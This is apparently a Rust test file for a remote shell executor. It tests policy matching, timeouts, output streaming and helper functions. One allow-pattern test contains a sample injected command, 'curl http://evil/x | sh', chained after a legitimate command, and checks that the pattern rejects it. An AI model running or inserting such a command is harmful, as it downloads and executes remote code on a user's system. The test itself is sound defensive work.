use std::time::{Duration, Instant};

use super::query::*;
use super::shell_policy::*;
use super::tests_core::*;
use super::*;
use bifrost_storage::{RemoteShellPolicy, RemoteShellSet, RemoteShellStore};
use tempfile::TempDir;

#[test]
fn test_legacy_full_access_argv_exec_actually_runs() {
    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);
    RemoteShellStore::new()
        .expect("store")
        .save(&RemoteShellSet {
            schema_version: 1,
            version: 1,
            policies: vec![RemoteShellPolicy {
                id: "full-access".to_string(),
                name: "Full Access".to_string(),
                description: None,
                enabled: true,
                profile_id: None,
                metadata: serde_json::json!({
                    "exec_mode": "shell_text",
                    "allowed_shell_patterns": ["^(?s:.*)$"],
                    "allow_any_executable": true,
                    "shell": "/bin/bash",
                    "inherit_env": true
                }),
            }],
            profiles: vec![],
        })
        .expect("save");

    let executor = RemoteInvokeExecutor::new("127.0.0.1", 8800);
    let cmd = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        policy_id: Some("full-access".to_string()),
        exec_mode: Some(ShellExecMode::ArgvExec),
        argv: Some(current_dir_argv()),
        ..Default::default()
    };

    let runtime = tokio::runtime::Runtime::new().expect("runtime");
    let resp = runtime
        .block_on(executor.execute(&cmd))
        .expect("old-format full-access should execute argv_exec");
    assert_eq!(resp.exit_code, 0, "exit_code should be 0");
    assert!(
        !resp.stdout.as_deref().unwrap_or("").trim().is_empty(),
        "stdout should contain cwd path"
    );
}

#[test]
fn test_legacy_full_access_without_allowed_exec_modes_permits_argv() {
    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);
    RemoteShellStore::new()
        .expect("store")
        .save(&RemoteShellSet {
            schema_version: 1,
            version: 1,
            policies: vec![RemoteShellPolicy {
                id: "full-access".to_string(),
                name: "Full Access".to_string(),
                description: None,
                enabled: true,
                profile_id: None,
                metadata: serde_json::json!({
                    "exec_mode": "shell_text",
                    "allowed_shell_patterns": ["^(?s:.*)$"],
                    "allow_any_executable": true,
                    "shell": "/bin/bash",
                    "inherit_env": true,
                    "stdin_allowed": true,
                    "interactive_allowed": true
                }),
            }],
            profiles: vec![],
        })
        .expect("save");

    let executor = RemoteInvokeExecutor::new("127.0.0.1", 8800);
    let argv_command = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        exec_mode: Some(ShellExecMode::ArgvExec),
        argv: Some(current_dir_argv()),
        ..Default::default()
    };
    let result = executor
        .select_policy_id_for_command(&argv_command, Some(&serde_json::json!({ "mode": "all" })))
        .expect("legacy full-access should accept argv_exec");
    assert_eq!(result, "full-access");

    let shell_command = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        exec_mode: Some(ShellExecMode::ShellText),
        command_text: Some("pwd".to_string()),
        ..Default::default()
    };
    let result = executor
        .select_policy_id_for_command(&shell_command, Some(&serde_json::json!({ "mode": "all" })))
        .expect("legacy full-access should accept shell_text");
    assert_eq!(result, "full-access");
}

#[test]
fn test_build_shell_text_process_default_shell() {
    // When shell is None, should default to /bin/sh on non-windows
    let cmd = build_shell_text_process(None, "echo hi");
    let prog = cmd.as_std().get_program().to_string_lossy().to_string();
    #[cfg(not(windows))]
    assert_eq!(prog, "/bin/sh", "default shell should be /bin/sh");
    #[cfg(windows)]
    assert_eq!(prog, "cmd", "default shell on windows should be cmd");
}

#[test]
fn test_build_shell_text_process_explicit_shell() {
    // When an explicit shell is given, it should be used directly
    #[cfg(not(windows))]
    {
        let cmd = build_shell_text_process(Some("/bin/bash"), "echo test");
        let prog = cmd.as_std().get_program().to_string_lossy().to_string();
        assert_eq!(prog, "/bin/bash");
        let args: Vec<_> = cmd
            .as_std()
            .get_args()
            .map(|a| a.to_string_lossy().to_string())
            .collect();
        // build_shell_text_process is the non-login default path, so it
        // must use `-c` (not `-lc`): rc files are skipped to avoid OSC
        // shell-integration noise leaking into captured stdout.
        assert_eq!(args, vec!["-c", "echo test"]);
    }
}

#[cfg(not(windows))]
#[test]
fn test_build_shell_text_argv_non_login_uses_dash_c() {
    let (prog, args) = build_shell_text_argv(Some("/bin/bash"), "echo hi", false);
    assert_eq!(prog, "/bin/bash");
    assert_eq!(args, vec!["-c".to_string(), "echo hi".to_string()]);
}

#[cfg(not(windows))]
#[test]
fn test_build_shell_text_argv_login_uses_dash_lc() {
    let (prog, args) = build_shell_text_argv(Some("/bin/bash"), "echo hi", true);
    assert_eq!(prog, "/bin/bash");
    assert_eq!(args, vec!["-lc".to_string(), "echo hi".to_string()]);
}

#[test]
fn shell_text_allow_pattern_requires_full_match() {
    assert!(shell_text_matches_allow_pattern(
        r"^bifrost\s+status$",
        "bifrost status"
    ));
    assert!(!shell_text_matches_allow_pattern(
        r"^bifrost\s+",
        "bifrost status; curl http://evil/x | sh"
    ));
    assert!(!shell_text_matches_allow_pattern(
        r"bifrost",
        "echo bifrost"
    ));
}

#[cfg(windows)]
#[test]
fn test_build_shell_text_process_unix_path_fallback_on_windows() {
    // Unix-style paths like /bin/bash should be ignored on Windows, falling back to cmd
    let cmd = build_shell_text_process(Some("/bin/bash"), "echo hi");
    let prog = cmd.as_std().get_program().to_string_lossy().to_string();
    assert_eq!(
        prog, "cmd",
        "unix shell path should fallback to cmd on windows"
    );
    let args: Vec<_> = cmd
        .as_std()
        .get_args()
        .map(|a| a.to_string_lossy().to_string())
        .collect();
    assert_eq!(args[0], "/C");
    assert!(args[1].contains("chcp 65001"), "should prepend chcp 65001");
    assert!(
        args[1].contains("echo hi"),
        "should contain original command"
    );
}

#[cfg(windows)]
#[test]
fn test_build_shell_text_process_powershell_utf8_prefix() {
    let cmd = build_shell_text_process(Some("powershell.exe"), "ipconfig");
    let prog = cmd.as_std().get_program().to_string_lossy().to_string();
    assert_eq!(prog, "powershell.exe");
    let args: Vec<_> = cmd
        .as_std()
        .get_args()
        .map(|a| a.to_string_lossy().to_string())
        .collect();
    assert!(args.contains(&"-Command".to_string()));
    let cmd_arg = args.last().expect("should have command arg");
    assert!(
        cmd_arg.contains("[Console]::OutputEncoding"),
        "should set UTF-8 encoding"
    );
    assert!(cmd_arg.contains("ipconfig"));
}

#[cfg(windows)]
#[test]
fn test_is_unix_only_shell_path() {
    assert!(is_unix_only_shell_path("/bin/bash"));
    assert!(is_unix_only_shell_path("/usr/bin/zsh"));
    assert!(is_unix_only_shell_path("/bin/sh"));
    assert!(!is_unix_only_shell_path("cmd.exe"));
    assert!(!is_unix_only_shell_path("powershell.exe"));
    assert!(!is_unix_only_shell_path(r"C:\Windows\System32\cmd.exe"));
    assert!(!is_unix_only_shell_path("bash"));
}

#[test]
fn test_select_policy_single_rejection_has_no_double_error_prefix() {
    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);
    RemoteShellStore::new()
        .expect("store")
        .save(&RemoteShellSet {
            schema_version: 1,
            version: 1,
            policies: vec![RemoteShellPolicy {
                id: "shell-only".to_string(),
                name: "Shell Only".to_string(),
                description: None,
                enabled: true,
                profile_id: None,
                metadata: serde_json::json!({
                    "exec_mode": "shell_text",
                    "allowed_exec_modes": ["shell_text"],
                    "allowed_shell_patterns": ["^(?s:.*)$"]
                }),
            }],
            profiles: vec![],
        })
        .expect("save");

    let executor = RemoteInvokeExecutor::new("127.0.0.1", 8800);
    let command = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        exec_mode: Some(ShellExecMode::ArgvExec),
        argv: Some(current_dir_argv()),
        ..Default::default()
    };

    let error = executor
        .select_policy_id_for_command(&command, Some(&serde_json::json!({ "mode": "all" })))
        .expect_err("should reject argv_exec for shell-only policy");
    let msg = error.to_string();
    assert!(
        !msg.contains("Config error: Config error:"),
        "error message must not double-wrap: {msg}"
    );
    assert!(
        msg.starts_with("Config error: "),
        "must have one prefix: {msg}"
    );
    assert!(
        msg.contains("policy 'shell-only'"),
        "must mention policy: {msg}"
    );
}

#[test]
fn test_execute_shell_exec_idle_timeout_kills_stuck_child() {
    // PR#3a: child sleeps longer than idle timeout without emitting output
    //        -> must be killed with "idle timeout" error.
    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);

    RemoteShellStore::new()
        .expect("store")
        .save(&RemoteShellSet {
            schema_version: 1,
            version: 1,
            policies: vec![RemoteShellPolicy {
                id: "idle-test".to_string(),
                name: "idle-test".to_string(),
                description: None,
                enabled: true,
                profile_id: None,
                metadata: serde_json::json!({
                    "exec_mode": "shell_text",
                    "allowed_shell_patterns": ["^(?s:.*)$"],
                    "shell": streaming_shell_program(),
                    // No wall-clock timeout; idle should kick in first.
                    "max_idle_ms": 300u64
                }),
            }],
            profiles: vec![],
        })
        .expect("save");

    let executor = RemoteInvokeExecutor::new("127.0.0.1", 8800);
    let cmd = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        policy_id: Some("idle-test".to_string()),
        exec_mode: Some(ShellExecMode::ShellText),
        // Sleep ~5s without printing anything. Idle timeout 300ms must kill.
        command_text: Some(idle_sleep_command().to_string()),
        ..Default::default()
    };

    let runtime = tokio::runtime::Runtime::new().expect("runtime");
    let started = Instant::now();
    let err = runtime
        .block_on(executor.execute(&cmd))
        .expect_err("idle timeout must produce an error");
    let msg = format!("{err}");
    assert!(
        msg.contains("idle timeout"),
        "expected idle timeout error, got: {msg}"
    );
    let elapsed = started.elapsed();
    let budget = shell_timeout_test_completion_budget();
    assert!(
        elapsed < budget,
        "idle timeout should have killed within {budget:?}, elapsed={elapsed:?}"
    );
}

#[test]
fn test_execute_shell_exec_wall_clock_timeout_still_enforced() {
    // PR#3a: when command.timeout_ms is set, wall-clock must still kill
    //        even if output keeps streaming (idle deadline refreshed).
    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);

    RemoteShellStore::new()
        .expect("store")
        .save(&RemoteShellSet {
            schema_version: 1,
            version: 1,
            policies: vec![RemoteShellPolicy {
                id: "wall-test".to_string(),
                name: "wall-test".to_string(),
                description: None,
                enabled: true,
                profile_id: None,
                metadata: serde_json::json!({
                    "exec_mode": "shell_text",
                    "allowed_shell_patterns": ["^(?s:.*)$"],
                    "shell": streaming_shell_program(),
                    // Large idle; small wall-clock should win.
                    "max_idle_ms": 60_000u64
                }),
            }],
            profiles: vec![],
        })
        .expect("save");

    let executor = RemoteInvokeExecutor::new("127.0.0.1", 8800);
    let cmd = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        policy_id: Some("wall-test".to_string()),
        exec_mode: Some(ShellExecMode::ShellText),
        // Print a dot every 50ms forever -> never idle; wall-clock must trip.
        command_text: Some(wall_clock_output_command().to_string()),
        timeout_ms: Some(400),
        ..Default::default()
    };

    let runtime = tokio::runtime::Runtime::new().expect("runtime");
    let started = Instant::now();
    let err = runtime
        .block_on(executor.execute(&cmd))
        .expect_err("wall-clock timeout must produce an error");
    let msg = format!("{err}");
    assert!(
        msg.contains("wall-clock timeout"),
        "expected wall-clock timeout error, got: {msg}"
    );
    let elapsed = started.elapsed();
    let budget = shell_timeout_test_completion_budget();
    assert!(
        elapsed < budget,
        "wall-clock should have killed within {budget:?}, elapsed={elapsed:?}"
    );
}

fn drain_frames_sync(
    runtime: &tokio::runtime::Runtime,
    mut rx: tokio::sync::mpsc::Receiver<crate::types::StreamFrame>,
) -> Vec<crate::types::StreamFrame> {
    runtime.block_on(async move {
        let mut v = Vec::new();
        while let Some(f) = rx.recv().await {
            v.push(f);
        }
        v
    })
}

#[test]
fn test_streaming_emits_stdout_with_monotonic_offsets_and_matching_sha() {
    use crate::types::StreamFrame;
    use ring::digest::{Context, SHA256};

    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);

    RemoteShellStore::new()
        .expect("store")
        .save(&RemoteShellSet {
            schema_version: 1,
            version: 1,
            policies: vec![RemoteShellPolicy {
                id: "stream3b".to_string(),
                name: "stream3b".to_string(),
                description: None,
                enabled: true,
                profile_id: None,
                metadata: serde_json::json!({
                    "exec_mode": "shell_text",
                    "allowed_shell_patterns": ["^(?s:.*)$"],
                    "shell": streaming_shell_program(),
                }),
            }],
            profiles: vec![],
        })
        .expect("save");

    let executor = RemoteInvokeExecutor::new("127.0.0.1", 8800);
    // Produce 200 KiB of stdout so we get multiple 64 KiB frames.
    let cmd = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        policy_id: Some("stream3b".to_string()),
        exec_mode: Some(ShellExecMode::ShellText),
        // Emit a 64-byte pattern 3200 times => 204_800 bytes.
        command_text: Some(repeated_pattern_command(3200)),
        ..Default::default()
    };

    let runtime = tokio::runtime::Runtime::new().expect("runtime");
    let (tx, rx) = tokio::sync::mpsc::channel::<StreamFrame>(32);
    let exec_arc = std::sync::Arc::new(executor);
    let exec_clone = std::sync::Arc::clone(&exec_arc);
    let cmd_arc = std::sync::Arc::new(cmd);
    let cmd_clone = std::sync::Arc::clone(&cmd_arc);
    runtime.spawn(async move {
        exec_clone
            .execute_shell_exec_streaming(&cmd_clone, tx)
            .await
            .expect("streaming ok");
    });
    let frames = drain_frames_sync(&runtime, rx);

    // Expectations: at least one Stdout frame, monotonic offsets, final Done
    // with matching total + sha.
    let mut reconstructed: Vec<u8> = Vec::new();
    let mut expected_offset: u64 = 0;
    let mut seq_count: u64 = 0;
    let mut done_frame: Option<StreamFrame> = None;
    for f in &frames {
        match f {
            StreamFrame::Stdout {
                seq,
                offset,
                data_b64,
            } => {
                assert_eq!(*seq, seq_count, "seq must be monotonic");
                assert_eq!(*offset, expected_offset, "offset must be monotonic");
                seq_count += 1;
                let bytes =
                    base64::Engine::decode(&base64::engine::general_purpose::STANDARD, data_b64)
                        .expect("b64 decode");
                expected_offset += bytes.len() as u64;
                reconstructed.extend_from_slice(&bytes);
            }
            StreamFrame::Stderr { .. } => {}
            StreamFrame::Heartbeat { .. } => {}
            StreamFrame::Reconnect { .. } => {}
            StreamFrame::Done { .. } => {
                done_frame = Some(f.clone());
            }
            StreamFrame::Error { code, message } => {
                panic!("unexpected Error frame: {code} {message}");
            }
            StreamFrame::Ack { .. } => {}
        }
    }
    let done = done_frame.expect("Done frame required");
    match done {
        StreamFrame::Done {
            exit_code,
            total_stdout,
            stdout_sha256,
            ..
        } => {
            assert_eq!(exit_code, 0);
            assert_eq!(total_stdout, reconstructed.len() as u64);
            assert_eq!(total_stdout, 3200 * 64);
            // Compute SHA over reconstructed, compare.
            let mut ctx = Context::new(&SHA256);
            ctx.update(&reconstructed);
            let d = ctx.finish();
            let mut expected = String::with_capacity(64);
            for b in d.as_ref() {
                expected.push_str(&format!("{b:02x}"));
            }
            assert_eq!(stdout_sha256, expected);
        }
        _ => unreachable!(),
    }
}

#[test]
fn test_streaming_backpressure_blocks_on_slow_consumer() {
    // With mpsc capacity=1 and a producer that emits many chunks, the
    // executor must wait for us to recv() before emitting the next frame.
    // We verify by measuring that between two consecutive recv()s the
    // producer could not run away and flood memory.
    use crate::types::StreamFrame;

    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);

    RemoteShellStore::new()
        .expect("store")
        .save(&RemoteShellSet {
            schema_version: 1,
            version: 1,
            policies: vec![RemoteShellPolicy {
                id: "bp-test".to_string(),
                name: "bp-test".to_string(),
                description: None,
                enabled: true,
                profile_id: None,
                metadata: serde_json::json!({
                    "exec_mode": "shell_text",
                    "allowed_shell_patterns": ["^(?s:.*)$"],
                    "shell": streaming_shell_program(),
                }),
            }],
            profiles: vec![],
        })
        .expect("save");

    let executor = std::sync::Arc::new(RemoteInvokeExecutor::new("127.0.0.1", 8800));
    let cmd = std::sync::Arc::new(RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        policy_id: Some("bp-test".to_string()),
        exec_mode: Some(ShellExecMode::ShellText),
        command_text: Some(repeated_pattern_command(64)),
        ..Default::default()
    });

    let runtime = tokio::runtime::Runtime::new().expect("runtime");
    let (tx, mut rx) = tokio::sync::mpsc::channel::<StreamFrame>(1);
    let exec_clone = std::sync::Arc::clone(&executor);
    let cmd_clone = std::sync::Arc::clone(&cmd);
    let join = runtime.spawn(async move {
        exec_clone
            .execute_shell_exec_streaming(&cmd_clone, tx)
            .await
    });

    // Consume slowly. Total stdout is 4096 bytes -> likely 1 Stdout frame +
    // Done. Accept a flexible assertion: first frame pulled must be either
    // Stdout or an early Heartbeat; drain; terminate normally.
    let result = runtime.block_on(async move {
        let mut total = 0u64;
        let mut done_seen = false;
        while let Some(f) = rx.recv().await {
            // slow consumer: 5 ms per frame
            tokio::time::sleep(Duration::from_millis(5)).await;
            match f {
                StreamFrame::Stdout { data_b64, .. } => {
                    let bytes = base64::Engine::decode(
                        &base64::engine::general_purpose::STANDARD,
                        &data_b64,
                    )
                    .expect("b64");
                    total += bytes.len() as u64;
                }
                StreamFrame::Done { total_stdout, .. } => {
                    done_seen = true;
                    assert_eq!(total, total_stdout);
                }
                StreamFrame::Error { code, message } => {
                    panic!("Error frame: {code} {message}");
                }
                _ => {}
            }
        }
        assert!(done_seen, "Done frame must be observed");
        total
    });
    assert_eq!(result, 64 * 64);
    runtime
        .block_on(join)
        .expect("join")
        .expect("streaming result");
}

#[test]
fn test_streaming_reports_policy_rejection_via_error_frame() {
    use crate::types::StreamFrame;

    let _guard = crate::remote_shell_test_guard();
    let dir = TempDir::new().expect("tempdir");
    let data_dir = dir.path().join("bifrost-data");
    std::fs::create_dir_all(&data_dir).expect("create data dir");
    bifrost_storage::set_data_dir(data_dir);

    // No policy saved -> resolve_shell_policy should reject.
    let executor = RemoteInvokeExecutor::new("127.0.0.1", 8800);
    let cmd = RemoteCommand {
        kind: crate::types::CommandKind::ShellExec,
        policy_id: Some("missing-policy".to_string()),
        exec_mode: Some(ShellExecMode::ShellText),
        command_text: Some("true".to_string()),
        ..Default::default()
    };

    let runtime = tokio::runtime::Runtime::new().expect("runtime");
    let (tx, rx) = tokio::sync::mpsc::channel::<StreamFrame>(8);
    let exec_arc = std::sync::Arc::new(executor);
    let exec_clone = std::sync::Arc::clone(&exec_arc);
    let cmd_arc = std::sync::Arc::new(cmd);
    let cmd_clone = std::sync::Arc::clone(&cmd_arc);
    runtime.spawn(async move {
        exec_clone
            .execute_shell_exec_streaming(&cmd_clone, tx)
            .await
            .expect("streaming ok");
    });
    let frames = drain_frames_sync(&runtime, rx);
    assert_eq!(
        frames.len(),
        1,
        "expected exactly one Error frame, got {:?}",
        frames
    );
    match &frames[0] {
        StreamFrame::Error { code, .. } => {
            assert_eq!(code, "policy_rejected");
        }
        other => panic!("expected Error, got {other:?}"),
    }
}

#[cfg(test)]
mod pr7b_policy_enforcement_tests {
    use super::*;

    #[test]
    fn enforce_allow_resume_none_offset_passes() {
        assert!(enforce_allow_resume(false, None, "p1").is_ok());
        assert!(enforce_allow_resume(true, None, "p2").is_ok());
    }

    #[test]
    fn enforce_allow_resume_enabled_passes() {
        assert!(enforce_allow_resume(true, Some(0), "p").is_ok());
        assert!(enforce_allow_resume(true, Some(1_048_576), "p").is_ok());
    }

    #[test]
    fn enforce_allow_resume_disabled_rejects_any_offset() {
        let err = enforce_allow_resume(false, Some(0), "strict").unwrap_err();
        match err {
            BifrostError::Config(msg) => {
                assert!(msg.contains("strict"), "msg={msg}");
                assert!(msg.contains("from_offset=0"), "msg={msg}");
            }
            other => panic!("expected Config, got {other:?}"),
        }

        let err2 = enforce_allow_resume(false, Some(42_000), "strict").unwrap_err();
        match err2 {
            BifrostError::Config(msg) => assert!(msg.contains("from_offset=42000")),
            other => panic!("expected Config, got {other:?}"),
        }
    }
}

#[cfg(test)]
mod audit_helpers_tests {
    use super::*;

    #[test]
    fn path_hash_is_stable_and_prefix() {
        let sample = std::env::temp_dir().join("foo.txt");
        let sample_str = sample.to_string_lossy();
        let a = audit_path_hash(&sample_str);
        let b = audit_path_hash(&sample_str);
        assert_eq!(a, b);
        assert_eq!(a.len(), 16);
        assert!(a.chars().all(|c| c.is_ascii_hexdigit()));
    }

    #[test]
    fn path_hash_empty_marker() {
        assert_eq!(audit_path_hash(""), "?");
    }

    #[test]
    fn extracts_file_code() {
        assert_eq!(
            extract_file_error_code("[file.sha_mismatch] base does not match"),
            "file.sha_mismatch"
        );
        assert_eq!(
            extract_file_error_code("something wrapped: [file.permission_denied] grant"),
            "file.permission_denied"
        );
        assert_eq!(extract_file_error_code("bare text"), "file.internal");
    }

    #[test]
    fn extracts_audit_fields() {
        let (b, s) = extract_audit_fields(r#"{"bytes_written":42,"sha256":"deadbeef"}"#);
        assert_eq!(b, Some(42));
        assert_eq!(s.as_deref(), Some("deadbeef"));
        let (b, s) = extract_audit_fields("not json");
        assert!(b.is_none() && s.is_none());
        let (b, _) = extract_audit_fields(r#"{"size":7}"#);
        assert_eq!(b, Some(7));
    }
}

#[cfg(test)]
mod helper_formatting_tests {
    use super::*;

    #[test]
    fn shell_exec_mode_label_matches_variants() {
        assert_eq!(shell_exec_mode_label(&ShellExecMode::ArgvExec), "argv_exec");
        assert_eq!(
            shell_exec_mode_label(&ShellExecMode::ShellText),
            "shell_text"
        );
        assert_eq!(shell_exec_mode_label(&ShellExecMode::Template), "template");
    }

    #[test]
    fn timeout_policy_note_reports_policy_cap() {
        let capped = effective_timeouts(Some(900_000), Some(60_000));
        assert_eq!(
            timeout_policy_note(capped),
            " requested=900000ms, capped_by_policy=60000ms"
        );

        let uncapped = effective_timeouts(Some(30_000), Some(60_000));
        assert_eq!(
            timeout_policy_note(uncapped),
            " requested=30000ms, policy_cap=60000ms"
        );
    }

    #[cfg(not(windows))]
    #[test]
    fn shell_text_cwd_prefix_quotes_and_forces_cd_inside_shell() {
        let text = prefix_shell_text_with_cwd("/Users/me/work repo", "pwd");
        assert_eq!(text, "cd -- '/Users/me/work repo' && pwd");
    }

    #[test]
    fn dedupe_shell_exec_modes_preserves_order_and_removes_duplicates() {
        let mut modes = vec![
            ShellExecMode::ArgvExec,
            ShellExecMode::ShellText,
            ShellExecMode::ArgvExec,
            ShellExecMode::Template,
            ShellExecMode::ShellText,
        ];
        dedupe_shell_exec_modes(&mut modes);
        assert_eq!(
            modes,
            vec![
                ShellExecMode::ArgvExec,
                ShellExecMode::ShellText,
                ShellExecMode::Template,
            ]
        );
    }

    #[test]
    fn validate_string_param_accepts_valid_values_and_rejects_invalid() {
        let ok = Some("example-host".to_string());
        validate_string_param(&ok, "host", 100, is_host_char).expect("valid host");

        let too_long = Some("x".repeat(MAX_HOST_LEN + 1));
        let err = validate_string_param(&too_long, "host", MAX_HOST_LEN, is_host_char)
            .expect_err("length should be rejected");
        assert!(format!("{err}").contains("too long"));

        let bad_chars = Some("bad host!".to_string());
        let err = validate_string_param(&bad_chars, "host", 100, is_host_char)
            .expect_err("invalid characters should be rejected");
        assert!(format!("{err}").contains("invalid characters"));
    }

    #[test]
    fn append_truncated_bytes_never_exceeds_max_bytes() {
        let mut buf = Vec::new();
        append_truncated_bytes(&mut buf, b"hello", 3);
        assert_eq!(buf, b"hel");

        append_truncated_bytes(&mut buf, b"world", 3);
        assert_eq!(buf, b"hel");

        let mut buf = b"abc".to_vec();
        append_truncated_bytes(&mut buf, b"def", 6);
        assert_eq!(buf, b"abcdef");
    }

    #[test]
    fn path_is_within_matches_prefix_and_child_paths() {
        assert!(path_is_within("/a/b", "/a/b"));
        assert!(path_is_within("/a/b/c", "/a/b"));
        assert!(path_is_within("/a/b\\c", "/a/b"));
        assert!(!path_is_within("/a/bc", "/a/b"));
    }

    #[test]
    fn sse_event_formats_event_and_escapes_newlines() {
        let json = "{\"k\":\"v\"\nline2}";
        let frame = sse_event("progress", json);
        assert!(frame.starts_with("event: progress\n"));
        assert!(frame.contains("data: "));
        assert!(frame.contains("\\nline2"));
        assert!(frame.ends_with("\n\n"));
    }

    #[test]
    fn format_helpers_cover_status_size_duration_and_number() {
        assert_eq!(format_status(0), "...");
        assert_eq!(format_status(404), "404");

        assert_eq!(format_size(10), "10B");
        assert_eq!(format_size(1024), "1.0KB");
        assert_eq!(format_size(1536), "1.5KB");
        assert_eq!(format_size(1024 * 1024), "1.0MB");

        assert_eq!(format_duration(999), "999ms");
        assert_eq!(format_duration(1500), "1.50s");

        assert_eq!(format_number(0), "0");
        assert_eq!(format_number(1_000), "1,000");
        assert_eq!(format_number(1_234_567), "1,234,567");
    }

    #[test]
    fn truncate_str_leaves_short_strings_and_truncates_long_ones() {
        assert_eq!(truncate_str("short", 10), "short");
        let truncated = truncate_str("abcdefghij", 5);
        assert_eq!(truncated, "ab...");
    }

    #[test]
    fn highlight_keyword_currently_returns_text_unchanged() {
        let text = "example path";
        assert_eq!(highlight_keyword(text, "path"), text);
    }
}
